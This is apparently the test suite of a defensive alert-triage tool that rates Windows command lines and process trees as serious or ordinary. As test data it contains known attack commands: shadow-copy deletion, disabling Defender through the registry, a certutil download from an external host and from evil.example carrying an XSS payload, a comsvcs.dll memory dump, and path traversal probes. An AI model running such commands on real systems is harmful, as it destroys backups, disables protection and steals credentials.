import assert from 'node:assert/strict'
import { access, readFile } from 'node:fs/promises'
import { before, test } from 'node:test'
import { Extractor } from '../src/engine/extract.ts'
import { programOf } from '../src/engine/events.ts'
import { loadCorpus } from '../src/pipeline/corpus.ts'
import { loadParts } from '../src/pipeline/knowledge.ts'
import { buildBehaviours, isTracked } from '../src/pipeline/ledger.ts'
import { loadReports } from '../src/pipeline/store.ts'
import { triageCard } from '../src/site/triage.ts'
import { zip } from '../src/site/zip.ts'
import { readAlert, readEvents } from '../src/triage/alert.ts'
import { ticket, triage, type Triage } from '../src/triage/assess.ts'
import { keyOf, merge, readDecisions, recall, type Decision } from '../src/triage/memory.ts'
import { commandKey, normality, type Baseline } from '../src/triage/baseline.ts'
import { openDesk, type DeskFiles, type OpenDesk } from '../src/triage/desk.ts'
import { Precedents } from '../src/triage/precedent.ts'
import { storyNote, tell } from '../src/triage/story.ts'
import { createApp } from '../src/cli/serve.ts'
import { Engine } from '../src/engine/verdict.ts'
import { loadKnowledge } from '../src/pipeline/knowledge.ts'
import type { AddressInfo } from 'node:net'

const ready = await access('.cache/corpus/sigma').then(() => true, () => false)
const skip = ready ? false : 'run `npm run corpus` first'
let desk: OpenDesk
const baseline = async (): Promise<Baseline> => JSON.parse(await readFile('data/baseline.json', 'utf8')) as Baseline
let vocabulary = new Extractor([])
before(async () => {
  if (!ready) return
  const [corpus, reports, parts, knowledge] = await Promise.all([loadCorpus(), loadReports(), loadParts(), loadKnowledge()])
  const engine = new Engine(corpus.rules)
  const library = [...buildBehaviours(reports, engine, corpus).values()].filter(b => isTracked(b.artifact))
    .map(b => ({ firstReported: b.firstReported, source: b.reports[0]!.sourceName, reports: b.reports.map(report => report.url), titles: b.reports.map(report => report.title), id: b.id, kind: b.artifact.kind, platform: b.artifact.platform, text: b.artifact.raw, outcome: b.verdict.outcome, ...(b.artifact.program && { program: b.artifact.program }) }))
  const files: DeskFiles = { rules: { commit: corpus.commits.sigma!, programs: corpus.programs, rules: corpus.rules }, behaviors: library, parts, microsoft: { queries: corpus.microsoft }, baseline: await baseline(), notes: { ...knowledge.all, sigmaOnly: [] } }
  desk = openDesk(files, engine)
  vocabulary = new Extractor(corpus.programs)
})
const ask = (text: string, parent = ''): Triage => {
  const [input] = readAlert(text, vocabulary)
  assert.ok(input, `not read as a command: ${text}`)
  return triage(input.artifact, desk, parent || input.parent)
}

test('ordinary commands are never called serious', { skip }, () => {
  for (const command of [
    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --lang=en-US', 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule',
    'gpupdate.exe /target:computer /force', 'ipconfig /all', 'ping.exe 10.0.0.5', 'msiexec.exe /i "C:\\Windows\\ccmcache\\1a\\7z2301-x64.msi" /qn /norestart',
    'powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\\Program Files\\Contoso\\Agent\\inventory.ps1"', 'schtasks.exe /query /fo csv',
    'reg.exe query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName', 'net use Z: \\\\fileserver\\share', 'taskkill /im notepad.exe',
    'C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl', 'git clone https://github.com/torvalds/linux.git',
    'docker run -d -p 80:80 nginx', 'npm install', 'sudo apt-get update', 'systemctl restart nginx', 'tar -czf /backup/home.tar.gz /home', 'cmd.exe /c dir C:\\',
    'robocopy D:\\data \\\\backup\\data /MIR /R:2', 'sc query wuauserv', 'ssh admin@10.0.0.4', 'netsh interface ip show config', 'wmic os get caption', 'powershell Get-Service',
  ]) assert.notEqual(ask(command).level, 'serious', command)
})

test('typical attacks are called serious', { skip }, () => {
  for (const [command, parent] of [
    ['vssadmin.exe delete shadows /all /quiet'], ['reg add "HKLM\\System\\CurrentControlSet\\Services\\WdFilter" /v "Start" /t REG_DWORD /d "4" /f'],
    ['certutil -urlcache -split -f http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe'], ['cmd.exe /c whoami', 'w3wp.exe'], ['powershell.exe -ep bypass -c Get-Date', 'WINWORD.EXE'],
    ['rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full'],
  ] as [string, string?][]) assert.equal(ask(command, parent).level, 'serious', command)
})

test('no answer calls a command safe, and every answer gives a reason or a next step', { skip }, () => {
  for (const command of ['ping.exe 10.0.0.5', 'foo.exe --bar', 'vssadmin.exe delete shadows /all /quiet']) {
    const result = ask(command)
    const text = ticket(result, () => [], 'abc', '2026-01-01')
    assert.doesNotMatch(text.replace(/does not make it safe/g, ''), /\bsafe\b/)
    assert.match(text, /\n- /)
  }
})

test('the parent decides rules that need it', { skip }, () => {
  const alone = ask('cmd.exe /c whoami').verdict.hits.length
  assert.ok(ask('cmd.exe /c whoami', 'C:\\Windows\\System32\\inetsrv\\w3wp.exe').verdict.hits.length > alone)
})

test('encoded text is never called the same command', { skip }, () => {
  const encoded = (text: string): string => `powershell.exe -nop -w hidden -enc ${Buffer.from(text, 'utf16le').toString('base64')}`
  const library = [{ id: 'a', kind: 'command' as const, platform: 'windows' as const, program: 'powershell.exe', text: encoded('Invoke-Something -Address one.example'), outcome: 'fires' as const }]
  assert.ok(new Precedents(library).find(encoded('Get-Service | Out-File C:\\services.txt'), 'powershell.exe').every(match => !match.same))
})

test('every note has a valid pattern and a plain sentence', async () => {
  for (const part of await loadParts()) {
    // An unquoted comma in the file would cut a sentence short and add a key.
    assert.deepEqual(Object.keys(part).filter(key => !['in', 'match', 'text', 'odd', 'ask'].includes(key)), [], part.text)
    new RegExp(part.match, 'i')
    if (part.in) new RegExp(part.in, 'i')
    assert.match(part.text, /^[A-Z].*\.$/, part.text)
    if (part.ask) assert.match(part.ask, /[.?]$/, part.ask)
  }
})

test('an alert is read as JSON, as event text and as labels', () => {
  const command = 'cmd.exe /c whoami'
  for (const text of [
    JSON.stringify({ DeviceName: 'a', ProcessCommandLine: command, InitiatingProcessFolderPath: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe' }),
    `A new process has been created.\n\nProcess Information:\n\tNew Process Name:\tC:\\Windows\\System32\\cmd.exe\n\tCreator Process Name:\tC:\\Windows\\System32\\inetsrv\\w3wp.exe\n\tProcess Command Line:\t${command}`,
    `Process Create:\nImage: C:\\Windows\\System32\\cmd.exe\nCommandLine: ${command}\nParentImage: C:\\Windows\\System32\\inetsrv\\w3wp.exe`,
    `Command line\n${command}\nInitiating process\nw3wp.exe`,
  ]) {
    const [input] = readAlert(text, vocabulary)
    assert.equal(input?.artifact.raw, command, text)
    assert.equal(programOf(`"${input?.parent}"`), 'w3wp.exe', text)
  }
  assert.deepEqual(readAlert('The user said the computer was slow yesterday.', vocabulary), [])
})

const cmd = (raw: string, parent = '') => ({ raw, parent })
const decision = (raw: string, part: Partial<Decision> = {}): Decision => ({ raw, parent: '', answer: 'normal', note: '', date: '2026-01-02', ...part })

test('a saved answer covers the same command only', () => {
  const past = [decision('C:\\Users\\ann\\tool.exe --run 1234567')]
  assert.ok(recall(past, cmd('c:\\users\\bob\\tool.exe  --run 7654321')))
  assert.equal(recall(past, cmd('C:\\Users\\ann\\other.exe --run 1234567')), undefined)
  assert.notEqual(keyOf(cmd('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A')), keyOf(cmd('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0B')))
  const web = [decision('cmd.exe /c whoami', { parent: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe' })]
  assert.ok(recall(web, cmd('cmd.exe /c whoami', 'W3WP.EXE')))
  assert.equal(recall(web, cmd('cmd.exe /c whoami', 'winword.exe')), undefined)
  assert.notEqual(keyOf(cmd('curl http://10.0.0.5/a')), keyOf(cmd('curl http://10.0.0.6/a')))
})

test('team files merge, and bad input is dropped', () => {
  const merged = merge([decision('a.exe'), decision('b.exe')], [decision('a.exe', { answer: 'bad' }), decision('b.exe', { date: '2025-01-01', note: 'old' })])
  assert.equal(recall(merged, cmd('a.exe'))?.answer, 'bad')
  assert.equal(recall(merged, cmd('b.exe'))?.note, '')
  assert.deepEqual(readDecisions('[{"raw":1},{"raw":"x","answer":"maybe","date":"2026-01-01"},null]'), [])
  assert.deepEqual(readDecisions('{}'), [])
})

test('the card and the ticket escape and defang what they are given', { skip }, () => {
  const result = ask('certutil.exe -urlcache -f http://evil.example/<img src=x onerror=alert(1)> C:\\Users\\Public\\a.exe')
  const html = triageCard(result, { root: './', commit: 'abc', seen: id => ({ id, text: '<img src=y>', title: '<img src=z>', url: 'https://a.example/', source: 's', date: '2026-01-01', more: 0 }), text: '"><img src=t>', live: true, decision: decision('<img src=q>', { note: '<img src=n>' }) })
  assert.doesNotMatch(html, /<img/)
  const text = ticket(result, () => [], 'abc', '2026-01-01')
  assert.match(text, /hxxp:\/\/evil\[\.\]example/)
  assert.doesNotMatch(text, /http:\/\/evil/)
})

test('the extension asks for the menu entry and nothing else', async () => {
  const manifest = JSON.parse(await readFile('extension/manifest.json', 'utf8'))
  assert.deepEqual(manifest.permissions, ['contextMenus'])
  assert.equal(manifest.host_permissions ?? manifest.content_scripts, undefined)
  assert.doesNotMatch(await readFile('extension/background.js', 'utf8'), /fetch|XMLHttp|executeScript|storage/)
})

test('the zip holds the files as they are', () => {
  const data = Buffer.from('hello')
  const file = zip([{ name: 'a.txt', data }])
  assert.equal(file.subarray(0, 4).toString('latin1'), 'PK\x03\x04')
  assert.equal(file.subarray(30 + 5, 30 + 5 + 5).toString(), 'hello')
  assert.equal(file.readUInt32LE(file.length - 6), file.indexOf('PK\x01\x02', 0, 'latin1'))
})

test('normal is what clean machines did, and a program can be out of place', async () => {
  const known = await baseline()
  const at = (command: string, image: string, parent = 'C:\\Windows\\System32\\services.exe') => normality(known, { command, image, parent })
  const service = at('C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule', 'C:\\Windows\\System32\\svchost.exe')
  assert.ok(service.same >= 3 && !service.misplaced && !service.strangeParent)
  assert.equal(at('svchost.exe -k netsvcs', 'C:\\Users\\ann\\AppData\\Roaming\\svchost.exe').misplaced, 'c:\\windows\\system32\\')
  assert.ok(at('C:\\Windows\\System32\\svchost.exe', 'C:\\Windows\\System32\\svchost.exe', 'C:\\Users\\ann\\Downloads\\invoice.exe').strangeParent?.includes('services'))
  // Names that every object has must not be read as data.
  for (const name of ['constructor.exe', '__proto__.exe', 'toString']) assert.equal(normality(known, { command: name }).machines, 0)
  assert.equal(commandKey('"C:\\Users\\ann\\a.exe" --id 4711'), commandKey('C:\\Users\\bob\\a.exe  --id 12'))
  assert.notEqual(commandKey('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A'), commandKey('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0B'))
})

test('a machine can be left out, so accuracy is not measured on known data', async () => {
  const known = await baseline()
  const command = Object.entries(known.commands).find(([key, mask]) => mask === 1 && /^c:\\windows\\system#\\\w+\.exe -/.test(key) && !/[#*].*[#*]/.test(key))
  assert.ok(command)
  const raw = command[0].replaceAll('#', '32').replaceAll('*', 'x')
  assert.equal(normality(known, { command: raw }).same, 1)
  assert.equal(normality(known, { command: raw }, 0b1111110).same, 0)
})

test('a recorded break-in becomes a tree with the shell under the web server', { skip }, async () => {
  const events = readEvents(await readFile('content/proxylogon.jsonl', 'utf8'))
  assert.equal(events.length, 13)
  const story = await tell(events, desk)
  assert.equal(story.level, 'serious')
  const [shell] = story.roots.filter(step => step.entry.artifact.raw === 'cmd /c whoami')
  assert.ok(shell?.children.some(step => step.entry.artifact.raw === 'whoami'))
  assert.ok(story.quiet > 0 && story.linked)
  assert.match(storyNote(story, desk.reportsOf, '2026-01-01'), /What ran:[\s\S]*cmd \/c whoami[\s\S]*To check:/)
})

test('a process ID that is used twice belongs to the last process that had it', { skip }, async () => {
  const row = (UtcTime: string, ProcessId: string, ParentProcessId: string, CommandLine: string) => ({ UtcTime, Computer: 'a', ProcessId, ParentProcessId, CommandLine, Image: `C:\\x\\${CommandLine.split(' ')[0]}` })
  const story = await tell(readEvents(JSON.stringify([
    row('2026-01-01 10:00:03', '9', '7', 'vssadmin.exe delete shadows /all /quiet'), row('2026-01-01 10:00:00', '7', '1', 'first.exe'), row('2026-01-01 10:00:02', '7', '7', 'second.exe'),
  ])), desk)
  const path: string[] = []
  for (let [step] = story.roots; step; [step] = step.children) path.push(step.entry.artifact.raw.split(' ')[0]!)
  assert.deepEqual(path, ['first.exe', 'second.exe', 'vssadmin.exe'])
})

test('a quiet log is not called clean', { skip }, async () => {
  const story = await tell(readEvents(JSON.stringify([1, 2].map(i => ({ CommandLine: 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule', Image: 'C:\\Windows\\System32\\svchost.exe', ProcessId: String(i) })))), desk)
  assert.equal(story.flagged.length, 0)
  assert.match(storyNote(story, () => [], '2026-01-01'), /Process logs do not show everything/)
})

test('the API answers JSON, and refuses what a foreign web page could send', { skip }, async () => {
  const app = createApp(desk, 'extension')
  await new Promise<void>(resolve => app.listen(0, '127.0.0.1', resolve))
  const url = `http://127.0.0.1:${(app.address() as AddressInfo).port}`
  const ask = (body: string, type = 'application/json') => fetch(`${url}/api/triage`, { method: 'POST', body, headers: { 'content-type': type } })
  try {
    const answer = await (await ask(JSON.stringify({ alert: 'cmd.exe /c whoami', parent: 'w3wp.exe' }))).json() as { level: string; findings: { parent: string; note: string }[] }
    assert.equal(answer.level, 'serious')
    assert.equal(answer.findings[0]!.parent, 'w3wp.exe')
    // The alert itself, as a SIEM exports it.
    assert.equal((await (await ask(JSON.stringify({ ProcessCommandLine: 'vssadmin.exe delete shadows /all /quiet' }))).json() as { level: string }).level, 'serious')
    assert.equal((await ask('{"alert":"whoami"}', 'text/plain')).status, 415)
    assert.equal((await ask('no json')).status, 400)
    assert.equal((await ask('{"alert":"The computer was slow."}')).status, 422)
    assert.equal((await fetch(`${url}/api/triage`)).status, 405)
    assert.equal((await fetch(`${url}/manifest.json`)).status, 200)
    for (const path of ['/..%2fpackage.json', '/%2e%2e/package.json', '/%zz']) assert.ok([400, 404].includes((await fetch(url + path)).status), path)
    assert.equal((await fetch(url)).headers.get('access-control-allow-origin'), null)
  } finally { app.close(); app.closeAllConnections() }
})
